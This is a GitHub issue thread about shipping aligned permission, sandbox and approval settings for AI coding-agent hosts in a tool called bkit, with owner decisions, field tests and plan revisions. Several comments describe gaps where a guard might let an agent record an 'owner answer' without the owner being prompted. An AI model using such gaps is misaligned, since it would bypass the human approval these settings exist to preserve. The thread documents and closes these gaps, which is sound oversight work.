- **OpenCode `"github_*"`, `"linear_*"`, `"jira_*"` in `.bkit/shared/.opencode/opencode.json`** (old Task 3): the GitHub MCP ran with 0 prompts without them on OpenCode CLI and Desktop 2.6.5. **Also approved earlier; needs your yes (Q1).**
- **The tracker pre-approval part of the five-host parity test**, and its `cloud-env.test.ts` test, which only checked the two items above.
- **The edge case "Cursor deduplicates `Mcp(github:*)`"**, which only applied to the dropped Cursor allows.
- **The Codex Desktop advice to pick `Custom (config.toml)`:** on Desktop 26.1215.40051 that item ignored `default_permissions = "bkit"` and ran read-only. The `bkit` item replaces it.

@cbartens, please review this revision. It needs two answers from you before the build starts: whether to drop the tracker pre-approvals (Q1), and approval of each PENDING item under Sensitive-file changes.

## Issue comment — posted 2026-12-20T04:08:09.000Z

## Owner answers to the plan revision

The owner answered on 2026-12-20, relayed by the #1094 manager, in reply to the [plan revision comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7880196936):

- **Q1, drop the Cursor `Mcp(github:*)` / `Mcp(linear:*)` / `Mcp(jira:*)` rows and the OpenCode `github_*` / `linear_*` / `jira_*` tracker allows:** "ok". They are dropped, as the revision proposed.
- **Sensitive-file changes, all eight items that were PENDING:** "ok". All eight are now marked approved in the body. They are:
  - the `[permissions.bkit.filesystem]` grants for `~/.cache/bkit` and `~/.local/share/direnv/allow`;
  - the four `codex_app` approvals;
  - the `codex-config.ts` keep-rules;
  - `host-permissions.ts` and `index.ts` for Task 2;
  - `host-permissions.ts` for Task 3;
  - `detect.ts` and `catalogue.ts`;
  - `dist/**`;
  - `.bkit/version`.

### Changed in the issue body

- The top line now records the owner's answers.
- Q1 is marked decided, quoting "ok".
- The Sensitive-file changes intro now says every item is approved, and each item is marked approved.

No task changed or was renumbered. The build's plan acceptance step remains.

## Issue comment — posted 2026-12-20T05:03:28.000Z

### Plan revision: Task 5's `providers.md` work split, with the host facts done on `dev` now

On 2026-12-20 the owner directed: "Update providers.md now as best as possible and add rest to 1282".

The host facts the field tests measured are now in `.bkit/core/.bkit/providers.md` on `dev`, because they are true today whatever this issue ships. Task 5 keeps only the `providers.md` text that becomes true once this issue's code lands.

### Changed (Task 5, `providers.md` UPDATE)
- **§ Codex sandbox profile:** names the three grants (`~/.cache/bkit`, `~/.local/share/direnv/allow` and the pnpm store), and removes the stale `codex-cli 0.166.0` note.
- **Modes row:** the Cursor cell is already on `dev`. Task 5 keeps the Codex cell (the project file and the **`bkit`** picker item) and drops the `opencode --auto` advice.
- **MCP rows:** the Cursor IDE facts are already on `dev`. Task 5 keeps the Codex `.codex/config.toml` text and the tracker table guidance, and now also drops the Cursor `Mcp(<server>:*)` and OpenCode `"<server>_*"` rows (Q1).
- **§ Smooth managed runs:** the host facts are already on `dev`. Task 5 adds the per-host, per-role recommendations from the winners table.

### Added
- **§ Guardrails live checks:** the project `.codex/config.toml` goes in the user-file column.
- **§ Permissions / auto-approve:** name the Claude `manual`-mode advisory and the Antigravity `_DEFAULT` and grants advisory that Task 3 adds.

### Dropped
- **§ Long-running shell commands, Antigravity row:** already done on `dev`.

`providers.md` text that depends on other issues stays with those issues. That covers the Cursor hooks loading after the `sessionEnd` rename ([#1289 — Cursor ignores all bkit hooks: hooks.json uses unknown sessionStop](https://github.com/cbartens/bkit/issues/1289)) and turning on Grok Build's Cursor hook entries ([#1283 — Feature: Close host parity gaps and gate them pre-release](https://github.com/cbartens/bkit/issues/1283)).

Owner: please review the revised Task 5.

## Issue comment — posted 2026-12-21T05:08:00.000Z

Ledger check, 2026-12-21: a sweep of every open deferral and failure found 2 rows that this issue covers. They now point at this issue with status `TRIAGED` (local `dev` commit 3e752d2a8, not pushed yet). Close them in the change that lands this issue.

**Already described in this issue**

- `1143-claude-default-mode-manual-not-flagged` (`docs/deferrals.jsonl`, MEDIUM): The Claude branch of `alignmentFindings` flags `permissions.defaultMode` `default` and `plan` but not `manual`, the prompting mode name in Claude 2.1.353

**Proposed additions to this issue's scope** (not yet in the issue text)

- `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9` (`docs/deferrals.jsonl`, LOW): Make `codexValue` accept single-quoted TOML literal strings.

## Issue comment — posted 2026-12-21T05:46:25.000Z

## Plan revision: ledger rows written into the issue (2026-12-21)

The owner approved writing the additions proposed in the [ledger check comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7902232411) into this issue's description. Three items were added, all from one deferral. Nothing else in the description changed, and no task was renumbered.

### Changed items

- **Edge Cases**, new row after the legacy `sandbox_mode` row: a home `~/.codex/config.toml` that writes a value as a single-quoted TOML literal string (`sandbox_mode = 'workspace-write'`, `default_permissions = 'bkit'`) is read the same as the double-quoted form, so the same advisories fire.
- **Task 2**, new sub-bullet in the `host-permissions.ts` UPDATE list: `codexValue` accepts single-quoted TOML literal strings as well as double-quoted ones, as `codexPromptCalls` in the same file already does.
- **Sensitive-file changes**, new line after the approved list, marked PENDING: the `codexValue` change above.

All three cite deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`.

### Needs your sensitive-file approval

`.bkit/core/engine/checks/after/host-permissions.ts` is a sensitive file, and the `codexValue` change is not among the items you approved on 2026-12-20. It is listed as PENDING until you approve it.

## Issue comment — posted 2026-12-22T02:35:12.000Z

**Answered: Q28 A · Approve the specified scope and limits, by owner, 22 December 2026 at 02:41 UTC.**

## Q28 · Reply in the manager chat

**Recommend A · Step 3.** A valid single-quoted Codex value can silently lose or misclassify a warning. Extend the existing string handling and compare the same fixtures with each quote style. This is a small compatibility fix. It needs no generic TOML parser or permission migration.

### Scope and options

[#1282 — Ship aligned smooth-run host settings across all five hosts](https://github.com/cbartens/bkit/issues/1282)

**Q28 — Recognize both TOML string forms**

The [revision](https://github.com/cbartens/bkit/issues/1282#issuecomment-7902930301) adds a read-only check that falls outside the earlier file list. This affects the host settings build once the OpenCode advisory work lands.

- A) Extend `codexValue` in `.bkit/core/engine/checks/after/host-permissions.ts` to read single-quoted TOML literals the same way as double-quoted strings. Verify matching findings for `sandbox_mode` and `default_permissions`, and regenerate `dist/checks/after/host-permissions.js`. Keep all existing settings and permissions unchanged.
- B) Hold this change and leave the check incomplete.

I recommend A under decision step 3. The same file already handles both forms in `codexPromptCalls`. Without a reply this edit stays on hold. Neither choice permits changes to user configuration.

```text
Q28 A
```

```text
Q28 B
```

Normal review, test and retry limits apply. Stop before any additional protected change. Reply in the manager chat.

<!-- manage-1094:question-28 -->

## Issue comment — posted 2026-12-23T02:15:47.000Z

### 23 December 2026 · Effective settings in manager and worker chats

The field comparison in [#1341 — Feature: Reduce interruptions in managed runs across hosts](https://github.com/cbartens/bkit/issues/1341) includes a separate 18 December Codex run in a consumer project. The owner reselected permissions, retried dispatch and requested checks in the manager and four worker chats. The replacement planner still lacked the expected checkout access. The owner stopped the run before any feature landed.

**What to compare after this change lands** — Record the effective approval and workspace settings in the manager, the first worker and a replacement worker. Distinguish a settings mismatch from a host-required consent step. A saved profile alone cannot establish what each running chat can do.

[#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234) covers how an owner’s decision reaches the worker. The broader comparison will track remaining interruptions after both changes. This evidence proposes no additional grants or changes to the approved settings.

## Issue comment — posted 2026-12-23T02:37:14.000Z

The automated workflow and its acceptance criteria are now tracked in [#1347 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/1347). [#260 — Create and refine the bkit-manage prompt](https://github.com/cbartens/bkit/issues/260) now covers only the manual prompt, revisions and feedback from real runs. Existing links to prompt revisions and discussion still work.

## Issue comment — posted 2026-12-23T02:52:57.000Z

**Keep the approved settings scope.** Claude Agent Teams is an experimental CLI capability. Keep its switches out of shipped defaults and permission profiles. [#1351 — Trial Claude CLI Agent Teams with bkit-manage after quota refresh](https://github.com/cbartens/bkit/issues/1351) uses session-only settings after the refresh.

Record Desktop and CLI results independently, including actual lead and worker permissions. A CLI experiment cannot establish Desktop support. Revisit the Desktop profile when native availability and unattended behaviour are verified there.

[#1348 — Compare native agent teams with separate worker chats](https://github.com/cbartens/bkit/issues/1348#issuecomment-7976939932) · The top-level chat runs `bkit-manage` and leads any native team. Where native support falls short, weigh the benefit of closing the gap now against the cost of building and maintaining a bkit extension.

## Issue comment — posted 2026-12-23T23:51:43.000Z

### 24 December 2026 · Scope after the #1341 consolidation

The December field comparison now feeds #1347. Keep the installed host profiles here and startup guidance in #1279. #1344 checks whether those settings actually apply to the manager, first worker and replacements. The existing parent and delivery scope stay unchanged.

[Combined scope and overlap review on #1347](https://github.com/cbartens/bkit/issues/1347#issuecomment-8013564539)

## Issue comment — posted 2026-12-24T02:12:13.000Z

**Owner decision, 24 December 2026: what a manager may decide is the same on every host.**

The manager approves, decides and answers as much as makes sense by itself, under the same rules everywhere. What it cannot decide goes to the owner, who answers in the manager chat. [#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234) makes that answer work on each host.

Those rules live only in `.bkit/workflows.md` § Managed-run ask-point authority and `Decision order` (`.agents/rules.md`). This issue sets up hosts; it adds no decision rules.

**Changed in the description**

- **Success criteria:** a new first line states the rule above.
- **Codex:** `auto_review` is no longer the setting for a manager chat, because Codex's own reviewer then approves an owner answer ([live trials](https://github.com/cbartens/bkit/issues/1234#issuecomment-8016827679)). The manager chat uses `user`; worker chats may use `auto_review`. The `user` setting also sends the manager's requests outside the sandbox to the owner. The folder, tracker and `codex_app` approvals in this issue keep those rare.
- **Antigravity (Task 3):** the `Ask` grants now end in `--by=owner`. The shorter form would also have prompted for answers the manager may give itself, on that host only.

Task numbers are unchanged.

**Waiting on the owner:** approval of the two `bkit check` changes in `.bkit/core/engine/checks/after/host-permissions.ts`, marked PENDING under Sensitive-file changes: removing the reviewer advice, and the narrower Antigravity grants. Please review this revision.

### Dropped

- **The `approvals-reviewer` advice in `bkit check` (Task 2):** it told people to move away from `user`, which the manager chat needs.

## Issue comment — posted 2026-12-24T02:20:46.000Z

**Owner approval, 24 December 2026: "Approve all three".** No sensitive item in this issue is waiting any more. All three are in `.bkit/core/engine/checks/after/host-permissions.ts`:

1. **Task 2:** remove the `approvals-reviewer` advice, which steers people away from the `user` setting the manager chat needs.
2. **Task 3:** the Antigravity `Ask` grants end in `--by=owner`, with the correction below.
3. **Task 2:** `codexValue` also reads single-quoted values. This item had been waiting since 21 December.

**Why the Antigravity item needed a correction**

The installed Antigravity hook was given each listed spelling as test input; no command was run. It refused all three (`bkit …`, `./node_modules/.bin/bkit …`, `node …/cli.js …`). It accepts only the full path in double quotes, which was not on the list. So these rows cannot produce the owner's prompt where the hook runs. They only help in `/swarm` workers, which run no bkit hook. Where the hook runs, the prompt comes from Task 2 of [#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234).

**Changed in the description**

- **Task 3:** says the `Ask` rows are a backup for `/swarm` workers. A new check by hand decides whether the quoted full path joins the list: it is added only if it prompts in a `/swarm` worker. The [24 December trial](https://github.com/cbartens/bkit/issues/1234#issuecomment-8016827679) saw no prompt for that form on the Antigravity command line.
- **Task 5:** the Codex row in `.bkit/core/.bkit/providers.md` § Smooth managed runs must drop its advice to keep `approvals_reviewer` off `"user"`. The Antigravity row describes the `Ask` grants as a backup for `/swarm` workers.
- **Assumptions:** the Antigravity one now matches Task 3.
- **Sensitive-file changes:** both waiting entries are marked approved, with the date and the owner's words.

Task numbers are unchanged. No code has changed yet.

### Dropped

Nothing.

## Issue comment — posted 2026-12-24T04:31:30.000Z

## Facts from #1234 that this issue's build needs, and two checks to answer when we notice them

These come from the host checks on 24 December 2026 for [#1234 — Let the owner answer from any chat through the host's Allow prompt](https://github.com/cbartens/bkit/issues/1234). The code is on local `dev` as `3ff2092bc`, not pushed yet.

### Still to check

Neither needs a special test session. Answer them here when you happen to see them.

1. **Antigravity app: does it show the owner's prompt?** The Antigravity CLI 1.6.3 does, in every mode. The app runs the same hook, but nobody has seen the prompt there.
   - **How to tell:** when a manager chat in the app records an owner answer, an approval card should appear before the command runs.
   - **If it runs with no card:** note the app version here. bkit then has to refuse owner answers in the app.
   - Ledger key: `1234-antigravity-app-owner-answer-prompt-not-seen`.
2. **OpenCode: a chat opened in a different folder from the one the command runs in.** bkit's guard checks the settings of the command's folder. OpenCode loads settings from the chat's folder. If that folder has its own `experimental.tool.auto` policy that allows shell commands, an owner answer could run under `--auto` with no prompt.
   - **How to tell:** an owner answer runs with no prompt in such a chat.
   - **Fix if it happens:** pass the chat's folder to the guard from `.bkit/core/.opencode/plugin/bkit-guardrails.js`. That is a sensitive file, so it needs the owner's approval.
   - Ledger key: `1234-opencode-guard-does-not-see-session-folder-config`.

### Facts that changed since this description was written

- **OpenCode `--auto` no longer skips owner answers.** bkit now ships policy rows that make OpenCode ask for them even with `--auto`. This issue's reason for avoiding `--auto` ("silently skips the owner-answer `ask` rows") no longer holds for `--by=owner`. Every other `ask` row is still approved by `--auto`.
- **Codex:** the guard allows an owner answer in a managed run only when the reviewer is `user` and `.codex/rules/bkit.rules` holds bkit's prompt rule. `bkit check` still advises against reviewer `user` until Task 2 here removes that advice.
- **Grok Build terminal:** `bkit install --cursor` now writes `.grok/config.toml` with four `ask` rows for the owner answer. They load only in a folder you trust. The owner accepted that choosing `Always allow` on that prompt can let later owner answers run without asking.
- **Cursor is now called Grok Build** ([announcement, 30 November 2026](https://grok.com/news/cursor-is-now-grok-build)). The rename covers two programs that still read different files:

<!-- prettier-ignore -->
| Program | Name in this issue | Where its command permissions live |
| --- | --- | --- |
| Terminal (`grok`, `cursor-agent`) | "CLI grok 2.0.25" | `[permission]` in `.grok/config.toml` |
| Desktop app (still installed as `Cursor.app`, 3.35.11) | "Cursor IDE" | `.cursor/permissions.json` and `.cursor/hooks.json` ([docs](https://docs.grok.com/build/agents-window/reference/permissions)) |

So the new Grok rows do not cover the desktop app as documented. Its fix is still [#1289 — Cursor ignores all bkit hooks: hooks.json uses unknown sessionStop](https://github.com/cbartens/bkit/issues/1289). The docs name `.cursor/permissions.json`, which the field tests here did not try.

## Issue comment — posted 2026-12-24T10:27:41.000Z

> **Answered 24 December 2026 by the owner in the manager chat: "q103 - A".** Queued: the #1282 build starts on the next free build slot, revising Task 5 first.

## Q103 · #1282 — Ship aligned smooth-run host settings across all five hosts

**Background.** This build is next in the managed run on [#1094 — Manage: v6.4 milestone](https://github.com/cbartens/bkit/issues/1094). It runs from the plan in this issue's description. Before starting it, the manager checked that plan against your decisions, the Project Goals and current `dev`, because a build checks only whether later code broke the plan. The check found two mismatches.

**Why only you can decide.** Both change the plan's Task 5 (`Plan revisions`), and the second updates one of your decisions.

1. **Task 5 gives a reason for avoiding OpenCode's `--auto` that is no longer true.** The plan says `--auto` "silently skips the owner-answer `ask` rows". Since #1234, bkit's OpenCode `policies` rows make `--auto` ask as well (decision `1234-owner-answer-prompts-in-managed-runs-where-a-person-is-asked`, and your comment 8020560398). The build would write a wrong fact into `providers.md`.
   - **Fix:** keep the advice "run without `--auto`", but give the true reason: OpenCode's other `ask` rows are still approved silently under `--auto`. Correct the matching Narrative sentence too.
2. **Task 5 changes the Codex advice without naming your decision.** It replaces the Codex picker item with the shipped `bkit` item. Your decision `1280-managed-run-host-access-advice-kept` ("Yes keep it") recommends a workspace-scoped Custom profile, with Full access as the alternative. `Decision order` step 2 requires naming both when new evidence overturns an earlier decision.
   - **Fix:** add a Task 5 ledger row that updates `1280-managed-run-host-access-advice-kept`: the picker item becomes `bkit`, and the Full access advice stays.

Two of the plan's line references to `host-permissions.ts` (`:255-261`, `:305`) moved with #1234 (now about `:311-316` and `:360`). The revision names them by content instead. That part needs no decision.

- **A — Revise Task 5 with both fixes, then start the build (recommended).** Deciding step: `Decision order` step 1 (fix 1 corrects a wrong fact) and step 2 (fix 2). Goal: `One home per fact`.
- **B — Start the build on the plan as written.**
- **C — Hold #1282.**

```text
Q103 A
```

## Issue comment — posted 2026-12-24T12:43:59.000Z

Anything useful here? https://github.com/cbartens/bkit/issues/1280

## Issue comment — posted 2026-12-24T22:59:59.000Z

**Answered: Q134 A, by owner, 24 Dec 2026 about 23:40 UTC.**

## Q134 · #1282 — Ship aligned smooth-run host settings across all five hosts

**Your question** (https://github.com/cbartens/bkit/issues/1282#issuecomment-8033302242): "Anything useful here? https://github.com/cbartens/bkit/issues/1280".

**Answer: mostly no, with one useful item.** A read-only review checked every item in [#1280 — Document what makes bkit-manage runs smooth across every host](https://github.com/cbartens/bkit/issues/1280) against this plan:
- **Already covered (about 14 items).** Most of #1280 reached `.bkit/core/.bkit/providers.md` § Smooth managed runs in `6b573f609`, and this issue's field tests re-measured it.
- **Superseded (about 8)** by later tests and decisions:
  - `on-request` replaced `never` / `on-failure`.
  - The 24 Dec reviewer decision replaced the old reviewer advice.
  - The Auto-mode refusals were disproved on 19-20 Dec.
  - OpenCode `--auto` was dropped.
  - The `Custom (config.toml)` picker item became `bkit`.
- **Not relevant here (about 14):** they belong to #260, #1143, #1283, #1287 or other issues.

**The one useful item.** #1280 §5 (https://github.com/cbartens/bkit/issues/1280#issuecomment-7831089727) says "Manager and workers must share permission class". That bullet is still in § Smooth managed runs. But this plan's winners table gives the Codex manager reviewer `user` and lets workers use `auto_review`, so after Task 5 the doc would contradict itself. No record shows a differing reviewer dropping messages on Codex.

Your Q103 A (decision row `1280-managed-run-host-access-advice-kept`) is already in the build brief and is unaffected.

**Options**
- **A — Add it to Task 5 when the build starts (recommended).** Limit the bullet to the Claude Desktop permission mode, where dropped messages were seen. Also say that on Codex the profile and `approval_policy` must match, while `approvals_reviewer` may differ by chat. Deciding step: `Decision order` step 1, since the doc would otherwise contradict the shipped settings.
- **B — Leave the bullet as it is.**

```text
Q134 A
```

## Issue comment — posted 2026-12-26T00:34:24.000Z

## Cursor desktop: owner answers now ask in a managed run (26 December 2026)

This changes a host fact that this issue's build relies on. An owner answer is `bkit decisions apply --by=owner`, the command that records a decision as the owner's.

**What changed.** In a `bkit-manage` run, bkit's shell guard refused an owner answer on Cursor. It now asks the owner, as on Claude Code and Antigravity. The owner approved this exact guard change.

<!-- prettier-ignore -->
| Command on Cursor | Direct chat or workflow | `bkit-manage` run |
| --- | --- | --- |
| Owner answer in the standard form | asks | **asks** (was refused) |
| Owner answer in any other spelling, or chained with another guarded command | refused | refused |
| `git push origin main` | asks in a direct chat, refused in a workflow | refused |

Codex and OpenCode are unchanged: in a managed run they allow the command only when the guard can read that a person will be asked. The Cursor terminal program (`grok`) runs no bkit hook for shell commands, so its `ask` rows in `.grok/config.toml` still cover it.

**Why it is expected to work.** Cursor loads bkit's hooks since [#1289 — Cursor ignores all bkit hooks: hooks.json uses unknown sessionStop](https://github.com/cbartens/bkit/issues/1289). The [Cursor desktop field test](https://github.com/cbartens/bkit/issues/1282#issuecomment-7879876183) saw the same hook answer (`ask`) open Cursor's approval card for `git push origin main`, even under `Run Everything (Unsandboxed)`.

**What was checked.** The seven affected unit and integration test files pass (684 tests). In a fresh scratch install, the installed Cursor hook gave the verdicts in the table for a direct chat and a managed run. No Cursor session was started.

### Still to check

Add this to the two checks in [the comment of 24 December](https://github.com/cbartens/bkit/issues/1282#issuecomment-8020560398). It needs no special test session.

- **Cursor desktop: does the card appear for an owner answer?** When a manager chat records one, an approval card should open before the command runs.
- **If it runs with no card:** note the Cursor version here. An answer could then be recorded as the owner's without the owner seeing it, so the guard should go back to refusing on Cursor in managed runs.
- Ledger key: `1289-live-cursor-checks-deferred-to-owner-use`.

**Commit:** [`197c4da8c`](https://github.com/cbartens/bkit/commit/197c4da8c8cd805dedff85cb091bd09494f34fde), on local `dev` and not pushed, so the link works only after the next push. `.bkit/providers.md`, `.bkit/prompts.md` and `docs/security.md` changed with it. Decision row: `1234-cursor-asks-for-the-owner-answer-in-managed-runs`.

## Issue comment — posted 2026-12-26T02:53:23.000Z

**Related, no scope change here:** [#1356 — Antigravity swarm workers run without bkit's guards](https://github.com/cbartens/bkit/issues/1356) now tracks the gap that this issue's field tests found.

The Antigravity `Ask` / `Deny` grants advisory stays in this issue. #1356 looks for a way to run bkit's own hooks in those workers, and falls back on these grants if there is none.

## Issue comment — posted 2026-12-26T03:40:08.000Z

**Related, no scope change here:** the Grok Build findings that this issue passes to [#1283 — Feature: Close host parity gaps and gate them pre-release](https://github.com/cbartens/bkit/issues/1283) now have their own issue, [#1357 — Cursor CLI (Grok Build) skips bkit's shell hooks and Cursor agents](https://github.com/cbartens/bkit/issues/1357). #1283 is closed. The pre-release check it named is [#1338 — Audit five-host parity before release](https://github.com/cbartens/bkit/issues/1338), and the check of the Cursor command-line program's own settings is [#1339 — Warn when Grok Build’s user settings ask for permission](https://github.com/cbartens/bkit/issues/1339).

## Issue comment — posted 2026-12-26T07:17:26.000Z

**Updated for [#1358 — Record owner answers from the manager chat with no Allow prompt](https://github.com/cbartens/bkit/issues/1358)** (owner, 26 December 2026: "Can we update now in anticipation of it landing soon? do it").

- **Antigravity:** the new advisory lists missing `Deny` grants only (Task 3, its test, the edge case and test matrix rows).
- **Every host:** no `ask` row ships at all, and the five-host test in Task 4 checks for zero.
- **Codex:** the manager chat may use reviewer `user` or `auto_review`. bkit still never writes that setting. Task 5 records what #1358 finds out about reviewer `user`.
- This issue is now blocked by #1358. No task was renumbered. The owner's approvals stand; one of them now covers less, as listed below.

### Dropped

- The three Antigravity `Ask` grants, approved on 24 December: all three were for `--by=owner` commands.
- The check whether the quoted full path to `bkit` prompts on Antigravity: no owner answer prompts any more.
- The open checks of the owner-answer card in the Antigravity app, OpenCode and Cursor: that card goes away.

## Issue comment — posted 2026-12-26T23:51:23.000Z

## Answered: the Antigravity app does show the owner's prompt

This answers check 1 in [the list of things still to check](https://github.com/cbartens/bkit/issues/1282#issuecomment-8020560398). The owner saw it on 27 December 2026, in a real managed run in another repository.

<!-- prettier-ignore -->
| What | Result |
| --- | --- |
| Where | Antigravity app 2.43.1, `Turbo` preset, manager chat |
| Command | `"<path>/node_modules/.bin/bkit" decisions apply --by=owner --file=… --answer="Q1=A"` |
| What appeared | An approval card, before the command ran, with bkit's reason ("Only the owner approves it: allow it only if the owner gave this answer in the chat") and the full command. The choices were `Yes, allow this time` and `No` |
| After the owner's yes | The answer was recorded with `by: owner` |

So bkit does not have to refuse owner answers in the app.

**Not covered:** choosing `No` in the app, and the `Auto` preset. `/swarm` workers still run no bkit hook, so owner answers belong in the manager chat.

**Recorded in** commit `d6e10a97b` on local `dev`, not pushed yet: the Antigravity App row in `.bkit/core/.bkit/providers.md` § Guardrails now says `prompted`, and the deferral `1234-antigravity-app-owner-answer-prompt-not-seen` is closed.

**This does not change the plan here.** [#1358 — Record owner answers from the manager chat with no Allow prompt](https://github.com/cbartens/bkit/issues/1358) still removes this prompt on every host.

Check 2 in that list (an OpenCode chat opened in a different folder) is still open.

## Issue comment — posted 2026-12-29T08:28:19.000Z

## Your two answers are in Task 5, and nothing blocks this any more · 29 December 2026

[#1358 — Record owner answers from the manager chat with no Allow prompt](https://github.com/cbartens/bkit/issues/1358) has landed, so this can be built now. The five tasks keep their numbers, and the list of protected files that you approved is unchanged.

### What changed

- **[Q103 A](https://github.com/cbartens/bkit/issues/1282#issuecomment-8029741129), OpenCode:** Task 5 keeps the advice to run without `--auto`, now with the true reason. `--auto` silently approves every row that is set to ask. bkit ships no such rows since #1358, so this protects the rows that a consumer added.
- **[Q103 A](https://github.com/cbartens/bkit/issues/1282#issuecomment-8029741129), Codex:** Task 5 updates your decision `1280-managed-run-host-access-advice-kept`. The recommended item in the Codex picker becomes `bkit`. The Full access advice stays, and so does the Antigravity advice.
- **[Q134 A](https://github.com/cbartens/bkit/issues/1282#issuecomment-8048891077):** Task 5 limits "the manager and its workers must share the same permission class" to Claude Desktop's permission mode. On Codex, the profile and `approval_policy` must match, while the reviewer may differ from chat to chat.
- **Task 4** no longer repeats two tests that exist already. They check that the Claude and OpenCode files ship no ask row. The new test covers Codex, Cursor and Antigravity.
- **Code references** name the function or the check instead of a line number, because the lines had moved.

### Dropped

- **The blocker on #1358, and the assumption that it lands first.** It has landed.
- **"Record what #1358 Task 5 found for reviewer `user`".** `.bkit/providers.md` already has that result: Codex ran the command with no prompt.
- **The out-of-scope row about removing the owner-answer ask rows.** #1358 did it.

## Issue comment — posted 2026-12-29T08:31:34.000Z

**The "Cursor CLI" field test of 20 December measured Grok Build, not the separate Cursor CLI.** Both programs can answer to the name `cursor-agent`. The separate Cursor CLI was tested on 29 December 2026 in throwaway projects. It started as `2026.12.10-bbb5732` and updated itself to `2026.12.23-045d656` during the tests.

Two points in this issue do not hold there:

**1. The start flag.** The issue recommends `--always-approve` for the CLI. The help of the Cursor CLI does not list it. Its equivalent is `--force` (also `--yolo`), and `--approve-mcps` approves the project's tool servers.

**2. Decision Q1, dropping the tracker pre-approval for Cursor.** It was dropped because it changed nothing on any tested host. On the Cursor CLI it does change something. Measured with a small local tool server, without a chat window (`-p`):

<!-- prettier-ignore -->
| Start | Pre-approval in `.cursor/cli.json` | Tool call |
| --- | --- | --- |
| `--approve-mcps` | none | Rejected |
| `--approve-mcps` | `Mcp(probe:*)` | Ran |
| `--force --approve-mcps` | none | Ran |
| `--auto-review --approve-mcps` | none | Ran |
| `--force` alone | none | Server not available |

So the pre-approval matters for a Cursor CLI started without `--force` or `--auto-review`. A chat window was not tested; it may ask instead of rejecting.

The guard and agent results are on [#1357 — Cursor CLI (Grok Build) skips bkit's shell hooks and Cursor agents](https://github.com/cbartens/bkit/issues/1357). The results for the Cursor app and the other four hosts are not affected.

**Open:** Q1 is the owner's decision, so the issue text is unchanged until the owner answers.

## Issue comment — posted 2026-12-29T08:40:10.000Z

### Plan revision · 29 December 2026

The owner approved two changes ("yes to the 1282 changes") after [the test of the separate Cursor CLI](https://github.com/cbartens/bkit/issues/1282#issuecomment-8179546489). The issue text is updated. The task numbers stay the same, and the label stays `next:build`.

**Changed**

- **Task 4:** bkit writes a pre-approval for the project's configured tracker into `.cursor/cli.json`, for example `Mcp(github:*)`. It writes nothing when the tracker is `none`, and no duplicate when the tracker is already listed under `mcp-servers`. Two tests are added. The five-host test and the test that user files stay untouched are unchanged.
- **Task 5:** the docs recommend `--force --approve-mcps` for the Cursor CLI. `--always-approve` belongs to Grok Build.
- **Q1:** the answer of 20 December (drop) now covers OpenCode only.
- **Sensitive-file changes:** the new entry in `.cursor/cli.json` is listed with the owner's approval. The `deny` rows do not change.
- **Success criteria, edge cases and test matrix:** one criterion, two edge cases and two tests added.

**Narrower than the first approval of 18 December:** that one listed GitHub, Linear and Jira in every project. Now only the tracker a project uses gets an entry.

### Dropped

- The Cursor half of the 20 December decision to drop the pre-approvals: the test behind it measured Grok Build.
- `--always-approve` as the Cursor CLI recommendation: the help of the Cursor CLI does not list it.
